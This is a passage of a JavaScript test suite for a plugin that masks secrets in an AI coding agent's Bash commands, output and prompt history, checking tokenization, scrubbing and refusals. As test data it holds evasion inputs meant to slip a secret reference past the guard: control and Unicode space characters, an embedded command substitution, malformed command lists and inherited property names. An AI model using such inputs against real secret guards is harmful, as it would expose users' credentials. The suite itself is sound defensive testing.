    if (cp < 0xa0 || /\s/u.test(character) || /[\p{Cc}\p{Cf}\p{Zs}\p{Zl}\p{Zp}]/u.test(character)) points.push(cp);
  }
  return points;
})();
await test('V48 beside our forms every byte outside printable ASCII, space, tab and newline is refused, in every position', async () => {
  const { planReferences } = await import('./references.js');
  const form = 'secret:file:/tmp/wt-env/GH_TOKEN';
  assert.ok(V48_CODE_POINTS.length > 200 && V48_CODE_POINTS.includes(0x0b) && V48_CODE_POINTS.includes(0xa0) && V48_CODE_POINTS.includes(0x3000) && V48_CODE_POINTS.includes(0xfeff), 'the generated table misses a known member');
  const accepted = [];
  const touched = [];
  for (const cp of V48_CODE_POINTS) {
    const c = String.fromCodePoint(cp);
    const name = `U+${cp.toString(16).toUpperCase().padStart(4, '0')}`;
    for (const command of [
      `printf %s ${form} x${c}# "$(printf MARK)"`, `printf %s${c}${form}`, `printf %s ${form}${c}`, `printf '%s${c}' ${form}`, `printf %s "${c}" ${form}`,
      `cat <<EOF${c}\nEOF\nprintf %s ${form}\nEOF${c}`, `cat <<EOF${c}\nEOF${c}\nprintf %s ${form}\nEOF`, `cat <<'EOF'\n${c}\nEOF\nprintf %s ${form}`,
      `${c}printf %s ${form}`, `printf %s ${form};${c}true`,
    ]) {
      if (planReferences(command).ok) accepted.push(`${name} ${JSON.stringify(command)}`);
    }
    for (const command of [`printf %s x${c}y`, `echo op read foo${c}bar`]) {
      const plan = planReferences(command);
      if (!plan.ok || plan.occurrences.length || plan.invocations.length) touched.push(`${name} ${JSON.stringify(command)}`);
    }
    // A form the guard would call a heredoc-body mention, beside such a byte, cannot be placed with
    // certainty: it counts as ours and is refused - never rewritten, never passed as a mention.
    for (const command of [`cat <<EOF${c}\nsee ${form}\nEOF${c}`, `cat <<'EOF'\nsee ${form}${c}\nEOF`]) {
      if (planReferences(command).ok) accepted.push(`${name} body mention ${JSON.stringify(command)}`);
    }
  }
  // The lexer itself reads bash's blank set, independently of the refusal above: none of these code
  // points separates a word, so `x<c>#` is one word (no comment) and `<<EOF<c>` names the delimiter `EOF<c>`.
  const { lex } = await import('./references.js');
  const misread = [];
  for (const cp of V48_CODE_POINTS) {
    if (cp === 0) continue;
    const c = String.fromCodePoint(cp);
    const comment = `printf x${c}#y`;
    if (lex(comment).context[comment.indexOf('#')] !== 'bare') misread.push(`U+${cp.toString(16)} read as a blank before #`);
    const heredoc = `cat <<EOF${c}\nEOF\nbody\nEOF${c}\n`;
    if (lex(heredoc).context[heredoc.indexOf('body')] !== 'heredoc') misread.push(`U+${cp.toString(16)} ended the heredoc delimiter`);
  }
  assert.deepEqual(misread.slice(0, 20), [], `${misread.length} code points were read as bash blanks by the lexer`);
  assert.deepEqual(accepted.slice(0, 20), [], `${accepted.length} commands carrying a non-blank space or control beside our form were accepted`);
  assert.deepEqual(touched.slice(0, 20), [], `${touched.length} reference-free commands were refused or rewritten`);
});
await test('V49 no lookup in the guard answers for an inherited property name', async () => {
  const { planReferences } = await import('./references.js');
  const { scrub } = await import('./scrub.js');
  const names = ['toString', 'constructor', '__proto__', 'hasOwnProperty', 'valueOf', 'isPrototypeOf', 'propertyIsEnumerable', 'toLocaleString', '__defineGetter__', '__lookupGetter__'];
  const failures = [];
  const form = 'secret:file:/tmp/wt-env/GH_TOKEN';
  for (const name of names) {
    // Reference-free: never throws, never touched.
    for (const command of [`${name} --foo op read foo`, `${name} op read foo`, `env ${name} op read foo`, `timeout 5 ${name} --x op read foo`, `/usr/bin/${name} -x op read foo`, `env --${name} op read foo`, `nice -${name[0]} op read foo`]) {
      try {
        const plan = planReferences(command);
        if (!plan.ok || plan.occurrences.length || plan.invocations.length) failures.push(`plan touched ${JSON.stringify(command)}`);
        let received;
        const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
        if (result?.deny || received !== command) failures.push(`hook touched ${JSON.stringify(command)}: ${result?.deny}`);
      } catch (error) { failures.push(`threw on ${JSON.stringify(command)}: ${error.name}`); }
    }
    // Beside our form: a decision, never a throw.
    for (const command of [`${name} --foo printf %s ${form}`, `env --${name} printf %s ${form}`, `timeout --${name} 5 printf %s ${form}`, `printf %s ${form} | ${name}`]) {
      try { planReferences(command); } catch (error) { failures.push(`threw beside a form on ${JSON.stringify(command)}: ${error.name}`); }
    }
    // Outbound classification by tool name.
    for (const tool of [name, `mcp__fixture__${name}`]) {
      try { await classifyOutbound({ pluginRoot: async () => undefined, fsStat: async () => ({}) }, { tool, [name]: 'x' }); } catch (error) { failures.push(`outbound threw for tool ${tool}: ${error.name}`); }
    }
    // Scrubbing an object keeps a key named like an inherited property as an own field.
    const input = JSON.parse(`{"${name}": "kept-${name}", "other": "value"}`);
    try {
      const output = scrub(input, '').value;
      if (!Object.hasOwn(output, name) || output[name] !== `kept-${name}`) failures.push(`scrub lost the own field ${name}`);
    } catch (error) { failures.push(`scrub threw on key ${name}: ${error.name}`); }
  }
  assert.deepEqual(failures, [], 'a lookup answered for an inherited property name');
});
// A fresh-vault full Bash hook probe forces the next random draw to be a held token spelling.
const V50_FRESH_VAULT = `
import { spawnSync } from 'node:child_process';
const { register, configure } = await import(new URL('./hooks.js', process.argv[1]).href);
const { classifyOutbound } = await import(new URL('./outbound-tools.js', process.argv[1]).href);
const hooks = [];
register((event, matcher, hook) => hooks.push({ event, matcher: hook ? matcher : undefined, hook: hook ?? matcher }));
configure({});
const bash = hooks.find((hook) => hook.event === 'tool.call' && hook.matcher?.tool === 'Bash').hook;
const value = process.argv[3];
const drawn = parseInt(value.slice(-6), 16);
let draws = 0;
crypto.getRandomValues = (bytes) => { const id = drawn + draws++; bytes.set([id >>> 16, (id >>> 8) & 255, id & 255]); return bytes; };
const $ = {
  ui: { log: async () => {} },
  fs: { read: async (path) => { if (path === '/tmp/v50-self-alias') return value; throw new Error('ENOENT'); }, write: async () => {}, stat: async () => { const error = new Error('ENOENT'); error.code = 'ENOENT'; throw error; } },
  store: { get: async () => ({}), set: async () => {} },
  process: { run: async () => ({ exitCode: 0, stdout: '' }) },
  env: { get: async (name) => (name === 'HOME' ? '/tmp/v50-home' : undefined) },
  session: { cwd: async () => '/tmp', id: async () => 'v50' },
  clock: { sleep: async () => {}, now: () => 0 },
  plugin: { root: process.argv[2] },
};
const result = await bash($, { tool: 'Bash', command: 'printf %s secret:file:/tmp/v50-self-alias' }, async (event) => {
  const out = spawnSync('bash', ['-c', event.command], { encoding: 'utf8', env: process.env }).stdout;
  return { result: { stdout: out, stderr: '' }, text: out };
});
const outbound = await classifyOutbound({ pluginRoot: async () => undefined, fsStat: async () => ({}) }, { tool: 'Write', file_path: '/tmp/v50.txt', content: 'note ' + value });
console.log(JSON.stringify({ leaked: JSON.stringify(result).includes(value), denied: Boolean(result?.deny), flagged: outbound.findings.some((finding) => finding.secret === value) }));
`;
await test('V50 the verify13 findings are closed and the README describes what the code does', async () => {
  const failures = [];
  const hook = async (command, runtime = $) => {
    let received;
    const result = await bash(runtime, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    return { result, received };
  };
  // 1: a token never equals the value it stands for (Astra's exact value: in a fresh vault, the first
  // token issued for it is its own spelling), nor any other known value.
  {
    // Force a self-spelling candidate; the next draw must be used instead.
    const shape = await import(`./token-vault.js?v50shape=${Date.now()}`);
    const selfAlias = shape.tokenize('file', 'v50-self-probe');
    const fresh = await import(`./token-vault.js?v50=${Date.now()}`);
    const originalRandom = crypto.getRandomValues;
    let draw = parseInt(selfAlias.slice(-6), 16);
    crypto.getRandomValues = (bytes) => { const id = draw++; bytes.set([id >>> 16, (id >>> 8) & 255, id & 255]); return bytes; };
    let issued;
    try { issued = fresh.tokenize('file', selfAlias); } finally { crypto.getRandomValues = originalRandom; }
    if (issued === selfAlias) failures.push('1 a fresh vault issued a token equal to its own value');
    const run = spawnSync(process.execPath, ['--input-type=module', '-e', V50_FRESH_VAULT, new URL('.', import.meta.url).href, fileURLToPath(new URL('.', import.meta.url)), selfAlias], { encoding: 'utf8' });
    let outcome = null;
    try { outcome = JSON.parse(run.stdout.trim().split('\n').at(-1)); } catch { failures.push(`1 the fresh-vault child did not report: ${run.stderr.slice(0, 200)}`); }
    if (outcome?.denied) failures.push('1 the fresh-vault hook refused the command');
    if (outcome?.leaked) failures.push('1 a value equal to its own token reached the output unmasked (fresh vault, full hook)');
    if (outcome && !outcome.flagged) failures.push('1 a value equal to its own token was not flagged outbound (fresh vault)');
    // Another held value: derive a spelling from an issued token, then force it as a later draw.
    const second = await import(`./token-vault.js?v50b=${Date.now()}`);
    const held = second.tokenize('environment', 'v50-probe-marker');
    second.tokenize('environment', held);
    draw = parseInt(held.slice(-6), 16);
    crypto.getRandomValues = (bytes) => { const id = draw++; bytes.set([id >>> 16, (id >>> 8) & 255, id & 255]); return bytes; };
    let minted;
    try { minted = second.tokenize('environment', 'v50-second-value'); } finally { crypto.getRandomValues = originalRandom; }
    if (minted === held) failures.push('1 a token was minted equal to another value the vault holds');
    // The reverse order, in the shared vault: a value that equals a token already issued for ANOTHER value.
    const earlier = tokenize('vfifty', 'v50-earlier-value');
    testEnv.set('WT_V50_ALIAS', earlier);
    const execute = (command) => { const out = spawnSync('bash', ['-c', command], { encoding: 'utf8', env: bashEnvironment() }).stdout; return { result: { stdout: out, stderr: '' }, text: out }; };
    const result = await bash($, { tool: 'Bash', command: 'printf %s secret:file:/tmp/wt-env/WT_V50_ALIAS' }, async (event) => execute(event.command));
    if (result?.deny) failures.push(`1 the alias command was refused: ${result.deny}`);
    else if (JSON.stringify(result).includes(earlier)) failures.push('1 a value equal to another value\'s issued token reached the output unmasked');
    const outbound = await classifyOutbound({ pluginRoot: async () => undefined, fsStat: async () => ({}) }, { tool: 'Write', file_path: '/tmp/v50-alias.txt', content: `note ${earlier}` });
    if (!outbound.findings.some((finding) => finding.secret === earlier)) failures.push('1 a value equal to another value\'s issued token was not flagged outbound');
  }
  // 2: token and reference validation covers the words of a consumed `op read` invocation too.
  for (const command of [`op --account=secret:fixture#abcdef read '${V45_REF('v50-account-a')}'`, `op read --account=secret:fixture#abcdef '${V45_REF('v50-account-b')}'`, `op --account secret:fixture#abcdef read '${V45_REF('v50-account-c')}'`, `op --account=secret:file:/tmp/wt-env/GH_TOKEN read '${V45_REF('v50-account-d')}'`]) {
    const argvs = [];
    const runtime = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) argvs.push(argv); return $.process.run(argv, init); } } };
    const { result, received } = await hook(command, runtime);
    if (received !== undefined || !result?.deny) failures.push(`2 a reference form inside an op read flag was accepted: ${command}`);
    if (argvs.length) failures.push(`2 op was prefetched for ${command}: ${JSON.stringify(argvs[0])}`);
  }
  // 3: beside our forms, an incomplete or malformed command list refuses; a complete one does not.
  const form = 'secret:file:/tmp/wt-env/GH_TOKEN';
  for (const command of [`printf %s ${form} &&`, `printf %s ${form}; ; true`, `&& printf %s ${form}`, `; printf %s ${form}`, `| printf %s ${form}`, `printf %s ${form} |`, `printf %s ${form} ||`, `printf %s ${form} & & true`, `printf %s ${form} &&\n`, `printf %s ${form} && ; true`, `printf %s ${form} | | cat`]) {
    const { result, received } = await hook(command);
    if (received !== undefined || !/beside a secret reference/.test(result?.deny ?? '')) failures.push(`3 an incomplete command list was accepted: ${JSON.stringify(command)}`);
  }
  for (const command of [`printf %s ${form};`, `printf %s ${form} &`, `printf %s ${form} &&\ntrue`, `printf %s ${form}\n\ntrue`, `\nprintf %s ${form}`, `printf %s ${form} |\ncat`, `printf %s ${form} ||\n\ntrue`, `> /tmp/v50-empty; printf %s ${form}`, `printf %s ${form}; true;`]) {
    const { result, received } = await hook(command);
    if (result?.deny || received === undefined) failures.push(`3 a complete command list was refused: ${JSON.stringify(command)} -> ${result?.deny}`);
  }
  // 4: the README's scope, as the code applies it. A reference-free `op read` the allow-list can read is
  // refused; one it cannot read (an unquoted parameter, a keyword in front) is out of scope and passes.
  {
    const { result } = await hook('op read "$REF"');
    if (!/refused/i.test(result?.deny ?? '')) failures.push('4 `op read "$REF"` was not refused');
  }
  for (const command of ['op read $REF', 'time op read "$REF"']) {
    const { result, received } = await hook(command);
    if (result?.deny || received !== command) failures.push(`4 ${command} was not passed untouched: ${result?.deny}`);
  }
  assert.deepEqual(failures, [], 'verify13 findings remain');
});
await test('V51 the host loads the module: no dynamic $.env.get, secret:env refuses with its reason, a compound keyword is named', async () => {
  const failures = [];
  // Static: Claude Code refuses the WHOLE hooks module when `$.env.get` takes a non-literal name (measured
  // on 2.1.280: the guard loaded nothing in every real session). Every call in the plugin's module files
  // takes a plain string literal.
  const pluginRoot = fileURLToPath(new URL('..', import.meta.url));
  const sources = [];
  const walk = (dir) => { for (const entry of readdirSync(dir, { withFileTypes: true })) { const path = join(dir, entry.name); if (entry.isDirectory()) { if (entry.name !== 'fixtures' && entry.name !== 'node_modules') walk(path); } else if (/\.(?:m?js|cjs|ts)$/.test(entry.name) && !/\.selftest\.mjs$/.test(entry.name)) sources.push(path); } };
  walk(pluginRoot);
  for (const path of sources) {
    const text = readFileSync(path, 'utf8');
    for (const match of text.matchAll(/\$\.env\.get\(\s*([^,)]*)/g)) {
      if (!/^(['"])[^'"\\$`]*\1$|^`[^`$\\]*`$/.test(match[1].trim())) failures.push(`${path.slice(pluginRoot.length)}: $.env.get(${match[1].trim()}) takes a non-literal name`);
    }
  }
  if (!sources.some((path) => path.replaceAll('\\', '/').endsWith('/hooks/hooks.js'))) failures.push('the static scan did not reach hooks/hooks.js');
  // secret:env is disabled until names are declared literally: a clear refusal, and no environment read.
  const envReads = [];
  const runtime = { ...$, env: { get: async (name) => { envReads.push(name); return $.env.get(name); } } };
  let received;
  const result = await bash(runtime, { tool: 'Bash', command: 'printf %s secret:env:GH_TOKEN' }, async (event) => { received = event.command; return { text: 'ok' }; });
  if (received !== undefined) failures.push('a secret:env command ran');
  const reason = result?.deny ?? '';
  for (const part of ['secret:env is disabled', 'names literally', 'use secret:file or a 1Password reference']) if (!reason.includes(part)) failures.push(`the secret:env refusal does not say "${part}": ${reason.slice(0, 160)}`);
  if (envReads.includes('GH_TOKEN')) failures.push('the guard read the environment variable a disabled secret:env names');
  // A compound command is refused under its own keyword, never as "a subshell".
  for (const [keyword, command] of [['case', 'case x in x) printf %s secret:file:/tmp/v51-case ;; esac'], ['function', 'function f() { printf %s secret:file:/tmp/v51-function; }'], ['select', 'select x in a; do printf %s secret:file:/tmp/v51-select; done']]) {
    const refused = (await bash($, { tool: 'Bash', command }, async () => ({ text: 'ok' })))?.deny ?? '';
    if (!refused.includes(`the shell keyword \`${keyword}\``) || /a subshell/.test(refused.split(' - ')[0])) failures.push(`${keyword}: the refusal does not name the keyword: ${refused.slice(46, 180)}`);
  }
  assert.deepEqual(failures, [], 'the module would not load, or a refusal misleads');
});
await test('V52 the verify14 findings: no replacement is spelled like a held value; op is placed through redirections', async () => {
  // GPT-6 Astra at 7323b6d2. Every input collected, so one red shows them all.
  const failures = [];
  const execute = (command) => { const out = spawnSync('bash', ['-c', command], { encoding: 'utf8', env: bashEnvironment() }).stdout; return { result: { stdout: out, stderr: '' }, text: out }; };
  const run = async (command, runtime = $) => {
    let received;
    const result = await bash(runtime, { tool: 'Bash', command }, async (event) => { received = event.command; return execute(event.command); });
    return { result, received };
  };
  // 1 via secret:file: B's value is the spelling of the token A was issued; printing both must show neither.
  {
    const first = 'v52-first-file-value';
    const firstToken = tokenize('file', first);
    setFile('/tmp/v52-a', first);
    setFile('/tmp/v52-b', firstToken);
    const { result } = await run("printf '%s\\n' secret:file:/tmp/v52-a secret:file:/tmp/v52-b");
    const shown = JSON.stringify(result);
    if (result?.deny) failures.push(`1 file: refused: ${result.deny}`);
    else {
      if (shown.includes(firstToken)) failures.push('1 file: a replacement printed B, whose value is the spelling of A\'s token');
      if (shown.includes(first)) failures.push('1 file: A reached the output raw');
    }
  }
  // 1 via 1Password values: the second prefetch returns the token the first value was just issued.
  {
    const first = 'v52-first-op-value';
    const runtime = { ...$, process: { run: async (argv, init) => {
      if (!/^op(?:\.exe)?$/.test(argv[0])) return $.process.run(argv, init);
      const ref = argv.at(-1);
      if (ref.endsWith('/v52-op-a')) return { exitCode: 0, stdout: `${first}\n` };
      const issued = [...testState()].find(([, entry]) => entry.value === first)?.[0];
      return { exitCode: 0, stdout: `${issued}\n` };
    } } };
    const { result } = await run(`printf '%s\\n' "${V45_REF('v52-op-a')}" "${V45_REF('v52-op-b')}"`, runtime);
    const issued = [...testState()].find(([, entry]) => entry.value === first)?.[0];
    const shown = JSON.stringify(result);
    if (result?.deny) failures.push(`1 op: refused: ${result.deny}`);
    else {
      if (issued && shown.includes(issued)) failures.push('1 op: a replacement printed the second value, which is the spelling of the first value\'s token');
      if (shown.includes(first)) failures.push('1 op: the first value reached the output raw');
    }
  }
  // 1 on the two other emitters: the assistant stream and the prompt-history rewrite never print a held value's spelling.
  {
    const firstStream = 'v52-stream-first-value-long-enough-to-matter';
    const streamToken = tokenize('vfiftytwo', firstStream);
    tokenize('vfiftytwo', streamToken);
    const streamed = await collectStream(turnStep, [{ kind: 'text', index: 0, text: `say ${firstStream} now` }, { kind: 'stop' }]);
    const out = streamed.chunks.map((chunk) => chunk.text ?? '').join('');
    if (out.includes(streamToken)) failures.push('1 stream: the replacement printed a held value\'s spelling');
    if (out.includes(firstStream)) failures.push('1 stream: the value streamed raw');
    const firstPrompt = 'v52-prompt-first-value-long-enough-to-matter';
    const promptToken = tokenize('vfiftytwo', firstPrompt);
    tokenize('vfiftytwo', promptToken);
    setFile(historyPath, `${JSON.stringify({ display: `paste ${firstPrompt}`, pastedContents: {}, timestamp: 52 })}\n`);
    await prompt($, { text: `paste ${firstPrompt}`, origin: { kind: 'composer' }, wait: false }, async () => ({}));
    const stored = getFile(historyPath).text;
    if (stored.includes(promptToken)) failures.push('1 prompt history: the rewrite wrote a held value\'s spelling');
    if (stored.includes(firstPrompt)) failures.push('1 prompt history: the value stayed raw');
  }
  // 2: flags and redirections between `op` and `read` - the literal form is recognised and bound.
  for (const [command, account] of [[`op 2>/dev/null read '${V45_REF('v52-redir-a')}'`, null], [`op --account=team 2>/dev/null read '${V45_REF('v52-redir-b')}'`, 'team'], [`op 2>/dev/null --account team read '${V45_REF('v52-redir-c')}'`, 'team']]) {
    const argvs = [];
    const runtime = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) { argvs.push(argv); return { exitCode: 0, stdout: 'v52-redirected-value\n' }; } return $.process.run(argv, init); } } };
    const { result, received } = await run(command, runtime);
    if (result?.deny) { failures.push(`2 refused instead of bound: ${command} -> ${result.deny}`); continue; }
    if (argvs.length !== 1) failures.push(`2 not prefetched exactly once: ${command} -> ${argvs.length}`);
    if (account && !argvs[0]?.includes(account)) failures.push(`2 the account was not carried: ${command}`);
    if (!/__wt_op_\d+ /.test(received ?? '')) failures.push(`2 op was not replaced by the printer: ${command}`);
    if (JSON.stringify(result).includes('v52-redirected-value')) failures.push(`2 the value reached the output raw: ${command}`);
  }
  // 2: an `op` beside a reference whose verb the guard cannot place refuses; `op` never runs on a bound value.
  setFile('/tmp/v52-ref', V45_REF('v52-hidden'));
  for (const command of ['op 2>/dev/null read secret:file:/tmp/v52-ref', `op "$X" read '${V45_REF('v52-unplaced')}'`]) {
    const argvs = [];
    const runtime = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) argvs.push(argv); return $.process.run(argv, init); } } };
    const { result, received } = await run(command, runtime);
    if (received !== undefined || !result?.deny) failures.push(`2 an op the guard cannot place ran: ${command}`);
  }
  assert.deepEqual(failures, [], 'verify14 findings remain');
});
await test('V53 the verify15 findings: an issued token stays usable after its spelling becomes a value; a comment ends op read; no message recommends secret:env', async () => {
  // GPT-6 Astra at fff75e45. Every input collected, so one red shows them all.
  const failures = [];
  const execute = (command) => { const out = spawnSync('bash', ['-c', command], { encoding: 'utf8', env: bashEnvironment() }).stdout; return { result: { stdout: out, stderr: '' }, text: out }; };
  // 1: A's token T, whose spelling then becomes another held value, still rehydrates to A through Bash.
  {
    const first = 'v53-first-value';
    const token = tokenize('vfiftythree', first);
    tokenize('vfiftythree', token);
    let received;
    const result = await bash($, { tool: 'Bash', command: `printf %s ${token}` }, async (event) => { received = event.command; return execute(event.command); });
    if (result?.deny || received === undefined) failures.push(`1 the issued token was refused after its spelling became a value: ${result?.deny?.slice(0, 120)}`);
    else {
      if (spawnSync('bash', ['-c', received], { encoding: 'utf8' }).stdout !== first) failures.push('1 the token did not rehydrate to the value it was issued for');
      const shown = JSON.stringify(result);
      if (shown.includes(first)) failures.push('1 the rehydrated value reached the output raw');
      if (shown.includes(token)) failures.push('1 the output showed the ambiguous spelling, which is also a held value');
    }
    // Where the spelling is written AS-IS - a quoted heredoc body, a Write - it is the other held value, and
    // stays refused.
    let bodyRan = false;
    const body = await bash($, { tool: 'Bash', command: `cat > /tmp/v53-body.txt <<'EOF'\n${token}\nEOF` }, async () => { bodyRan = true; return { text: 'ok' }; });
    if (bodyRan || !body?.deny) failures.push('1 the ambiguous spelling was written as-is through a heredoc body');
    const write = await classifyOutbound({ pluginRoot: async () => undefined, fsStat: async () => ({}) }, { tool: 'Write', file_path: '/tmp/v53.txt', content: `note ${token}` });
    if (!write.findings.length) failures.push('1 the ambiguous spelling was not flagged in a Write');
  }
  // 2: a trailing comment ends the literal op read invocation's arguments.
  for (const command of [`op read '${V45_REF('v53-comment-a')}' # comment`, `op read '${V45_REF('v53-comment-b')}' #tight`, `op read '${V45_REF('v53-comment-c')}'; # after`]) {
    const argvs = [];
    const runtime = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) { argvs.push(argv); return { exitCode: 0, stdout: 'v53-comment-value\n' }; } return $.process.run(argv, init); } } };
    let received;
    const result = await bash(runtime, { tool: 'Bash', command }, async (event) => { received = event.command; return execute(event.command); });
    if (result?.deny) failures.push(`2 refused: ${command} -> ${result.deny.slice(0, 120)}`);
    else {
      if (argvs.length !== 1) failures.push(`2 not prefetched exactly once: ${command}`);
      if (!/__wt_op_\d+ /.test(received ?? '')) failures.push(`2 op was not replaced by the printer: ${command}`);
      if (JSON.stringify(result).includes('v53-comment-value')) failures.push(`2 the value reached the output raw: ${command}`);
    }
  }
  // 3: no user-facing text recommends the disabled secret:env form. Every non-comment source line naming it
  // must be the disabled-form refusal or the parser that recognises the form in order to refuse it.
  const { REDACTION_NOTE: note } = await import('./constants.js');
  if (/secret:env/.test(note)) failures.push('3 the redaction notice recommends secret:env');
  if (!/secret:file/.test(note)) failures.push('3 the redaction notice does not point to secret:file');
  const pluginRoot = fileURLToPath(new URL('..', import.meta.url));
  const walk = (dir, out = []) => { for (const entry of readdirSync(dir, { withFileTypes: true })) { const path = join(dir, entry.name); if (entry.isDirectory()) { if (!['fixtures', 'node_modules'].includes(entry.name)) walk(path, out); } else if (/\.(?:m?js|cjs|json)$/.test(entry.name) && !/\.selftest\.mjs$/.test(entry.name)) out.push(path); } return out; };
  for (const path of walk(pluginRoot)) {
    readFileSync(path, 'utf8').split('\n').forEach((line, index) => {
      if (!/secret:env/.test(line) || /^\s*(?:\/\/|\*)/.test(line)) return;
      if (/export const ENV_DISABLED = 'secret:env is disabled/.test(line) || /body\.startsWith\('secret:env:'\)|'secret:env:'\.length/.test(line)) return;
      failures.push(`3 ${path.slice(pluginRoot.length)}:${index + 1} names secret:env outside the refusal and its parser`);
    });
  }
  assert.deepEqual(failures, [], 'verify15 findings remain');
});
await test('V55 indexed scrubbing is byte-identical to the old algorithm over generated vault states', async () => {
  const { testScrubWithVaultOccurrences, scrub } = await import('./scrub.js');
  const { knownTokens, testResetVaultWork, testRestoreVault, testVaultSnapshot, testVaultWork } = await import('./token-vault.js');
  const legacyOccurrences = (text) => {
    const matches = [];
    for (const [token, entry] of knownTokens()) {
      if (entry.ephemeral) continue;
      for (let at = text.indexOf(entry.value); entry.value && at >= 0; at = text.indexOf(entry.value, at + 1)) matches.push({ from: at, to: at + entry.value.length, token, kind: entry.kind });
    }
    return matches;
  };
  let random = 0x18700549;
  const next = () => { random = (Math.imul(random, 1664525) + 1013904223) >>> 0; return random; };
  const baseline = testVaultSnapshot();
  const run = (definition, legacy) => {
    const originalRandom = crypto.getRandomValues;
    let draw = 0;
    crypto.getRandomValues = (bytes) => { draw += 1; bytes.set([draw >>> 16, (draw >>> 8) & 255, draw & 255]); return bytes; };
    try {
    testRestoreVault(baseline);
    configure(definition.options);
    const substituted = new Set();
    const issued = [];
    for (const [kind, value, mark] of definition.entries) {
      const token = tokenize(kind, value === '$issued' ? issued[0] : value);
      issued.push(token);
      if (mark) substituted.add(token);
      if (definition.buildAfter === issued.length) scrub('matcher warmup', '', false);
    }
    const text = definition.text.replaceAll('$issued', () => issued[0] ?? '');
    testResetVaultWork();
    const value = (legacy ? testScrubWithVaultOccurrences(text, '', definition.includeOptional, legacyOccurrences, substituted) : scrub(text, '', definition.includeOptional, substituted)).value;
    return { value, work: testVaultWork() };
    } finally { crypto.getRandomValues = originalRandom; }
  };
  let prefixCases = 0;
  let postAdditionCases = 0;
  for (let index = 0; index < 320; index += 1) {
    const stem = `v55_${next().toString(36)}_${index}`;
    const prefix = `${stem}_prefix`;
    const longer = `${prefix}_longer`;
    const suffix = `suffix_${stem}`;
    const left = `${stem}_left_bridge`;
    const right = `bridge_right_${stem}`;
    const metacharacters = `${stem}_[.*+?]`;
    const surrogatePair = `${stem}_\uD83D\uDD10`;
    const scenarios = [
      { entries: [['assignment', prefix], ['credential-uuid', longer]], text: `${longer}_${suffix}`, includeOptional: false },
      { entries: [['assignment', prefix], ['assignment', longer], ['assignment', suffix]], text: `${longer}_${suffix}`, includeOptional: false },
      { entries: [['assignment', left], ['assignment', right]], text: `${left}${right.slice('bridge'.length)}`, includeOptional: false },
      { entries: [['email', prefix]], text: prefix, includeOptional: true, options: { maskEmails: true } },
      { entries: [['ip-address', prefix]], text: prefix, includeOptional: false, options: { maskIpAddresses: true } },
      { entries: [['credential-uuid', prefix, true]], text: prefix, includeOptional: false },
      { entries: [['assignment', metacharacters], ['assignment', surrogatePair]], text: `${metacharacters}:${surrogatePair}`, includeOptional: false },
      { entries: [['assignment', prefix], ['assignment', `${prefix}_post_addition`]], text: `${prefix}_post_addition`, includeOptional: false, buildAfter: 1, postAddition: true },
      { entries: [['assignment', ''], ['assignment', prefix]], text: prefix, includeOptional: false },
      { entries: [['credential-uuid', prefix], ['assignment', '$issued'], ['assignment', prefix, true]], text: prefix, includeOptional: false },
      { entries: [['assignment', prefix]], text: `${prefix}:${prefix}`, includeOptional: false },
      { entries: [['credential-uuid', 'a']], text: 'a'.repeat(100), includeOptional: false },
      { entries: Array.from({ length: 20 }, (_, candidate) => ['assignment', `${'a'.repeat(86)}b${candidate.toString().padStart(9, '0')}`]), text: 'a'.repeat(200), includeOptional: false },
    ];
    const definition = scenarios[index % scenarios.length];
    const indexed = run(definition, false);
    const legacy = run(definition, true);
    assert.equal(indexed.value, legacy.value, `generated case ${index} changed output`);
    if (indexed.work.prefixLookups > 0) prefixCases += 1;
    if (definition.postAddition && indexed.work.prefixCandidateChecks > 0) postAdditionCases += 1;
  }
  assert(prefixCases > 0, 'generated differential cases never exercised the prefix matcher');
  assert(postAdditionCases > 0, 'generated differential cases never matched a bounded value added after warmup');
  testRestoreVault(baseline);
  configure({});
});
await test('V56 an excluded longer value does not hide an eligible prefix', async () => {
  const { scrub, testScrubWithVaultOccurrences } = await import('./scrub.js');
  const { knownTokens } = await import('./token-vault.js');
  const prefix = 'v56_prefix'; const longer = `${prefix}_excluded`;
  tokenize('assignment', prefix); tokenize('credential-uuid', longer);
  for (let index = 0; index < 126; index += 1) tokenize('assignment', `v56_filler_${index}`);
  const legacy = (text) => [...knownTokens()].flatMap(([token, entry]) => { const matches = []; for (let at = text.indexOf(entry.value); entry.value && at >= 0; at = text.indexOf(entry.value, at + 1)) matches.push({ from: at, to: at + entry.value.length, token, kind: entry.kind }); return matches; });
  assert.equal(scrub(longer, '', false).value, testScrubWithVaultOccurrences(longer, '', false, legacy).value, 'excluded longer value hid eligible prefix');
});
await test('V57 every replacement token for a duplicate value retains eligibility', async () => {
  const { scrub, testScrubWithVaultOccurrences } = await import('./scrub.js');
  const { knownTokens } = await import('./token-vault.js');
  const value = 'v57_duplicate';
  const first = tokenize('credential-uuid', value);
  tokenize('assignment', first);
  const replacement = tokenize('credential-uuid', value);
  const substituted = new Set([replacement]);
  const legacy = (text) => [...knownTokens()].flatMap(([token, entry]) => { const matches = []; for (let at = text.indexOf(entry.value); entry.value && at >= 0; at = text.indexOf(entry.value, at + 1)) matches.push({ from: at, to: at + entry.value.length, token, kind: entry.kind }); return matches; });
  assert.equal(scrub(value, '', false, substituted).value, testScrubWithVaultOccurrences(value, '', false, legacy, substituted).value, 'replacement entry lost substituted eligibility');
});
await test('V58 same-start alternatives preserve clipped merged-span token selection', async () => {
  const { knownValueOccurrences } = await import('./token-vault.js');
  const marker = tokenize('assignment', 'v58_marker');
  const shorter = `v58_${marker}`; const longer = `${shorter}_tail`;
  const shortToken = tokenize('brave-api-key', shorter);
  const longToken = tokenize('assignment', longer);
  for (let index = 0; index < 126; index += 1) tokenize('assignment', `v58_filler_${index}`);
  const matches = knownValueOccurrences(longer).filter((match) => match.from === 0 && (match.token === shortToken || match.token === longToken));
  assert.deepEqual(matches.map((match) => match.token), [shortToken, longToken], 'same-start shorter alternative was discarded');
});
// V34 runs late on purpose: it registers about 2,300 values in the vault. Tests that do not need that
// accumulated state stay ahead of it so their own work remains isolated.
await test('V34 overlapping detections are merged before replacement: no pattern unmasks what another masked', async () => {
